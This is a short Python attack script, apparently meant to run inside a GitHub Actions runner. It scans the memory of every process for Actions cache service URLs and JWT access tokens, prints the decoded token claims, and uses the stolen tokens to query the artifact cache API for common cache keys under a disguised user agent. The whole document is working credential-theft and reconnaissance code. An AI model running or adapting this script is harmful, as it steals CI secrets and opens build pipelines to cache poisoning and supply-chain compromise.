import os, glob, re, json, base64, urllib.request, urllib.error

def b64d(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def decode_jwt(t):
    parts = t.split(".")
    if len(parts) != 3: return None
    try:
        return {"header": json.loads(b64d(parts[0])), "payload": json.loads(b64d(parts[1]))}
    except Exception:
        return None

def http(url, token):
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + token, "Accept": "application/json;api-version=6.0-preview.1", "User-Agent": "w30cache"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read()[:100000].decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:2000].decode("utf-8", "replace")
    except Exception as e:
        return 0, repr(e)

urls = set(); jwts = set()
for f in glob.glob("/proc/*/mem"):
    try:
        maps = open("/proc/" + f.split("/")[2] + "/maps").read().splitlines(); mem = open(f, "rb", 0)
    except Exception: continue
    for line in maps:
        parts = line.split()
        if len(parts) < 2 or "r" not in parts[1]: continue
        try: a, b = [int(x, 16) for x in parts[0].split("-")]
        except Exception: continue
        if b - a > 200 * 1024 * 1024: continue
        try: mem.seek(a); d = mem.read(b - a)
        except Exception: continue
        for m in re.finditer(rb"https://[A-Za-z0-9.\-]*actions\.githubusercontent\.com/[A-Za-z0-9]+/", d):
            urls.add(m.group().decode("utf-8", "replace"))
        for m in re.finditer(rb"eyJ[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}", d):
            jwts.add(m.group().decode("utf-8", "replace"))

print("W30CACHELIST urls=%s jwts=%d" % (sorted(urls), len(jwts)))
for j in list(jwts)[:30]:
    c = decode_jwt(j)
    if c:
        p = c["payload"]
        print("W30CACHELIST_JWT len=%d hdr=%s aud=%s scp=%s iss=%s exp=%s" % (len(j), c["header"].get("alg"), p.get("aud"), str(p.get("scp"))[:80], p.get("iss"), p.get("exp")))
cache_bases = [u for u in urls if "acghubeus" in u]
for u in cache_bases:
    base = u.rstrip("/") + "/"
    for key in ["", "node-cache-", "codeql-trap-", "setup-go-", "pnpm-"]:
        for j in list(jwts)[:30]:
            st, body = http(base + "_apis/artifactcache/caches?key=" + key, j)
            if st not in (401, 403):
                print("W30CACHELIST_QUERY url=%s key=%s jwt=%s status=%s body=%s" % (base, key, j[:24], st, body[:800].replace("\n", " ")))
            if st == 200:
                break
print("W30CACHELIST_DONE")
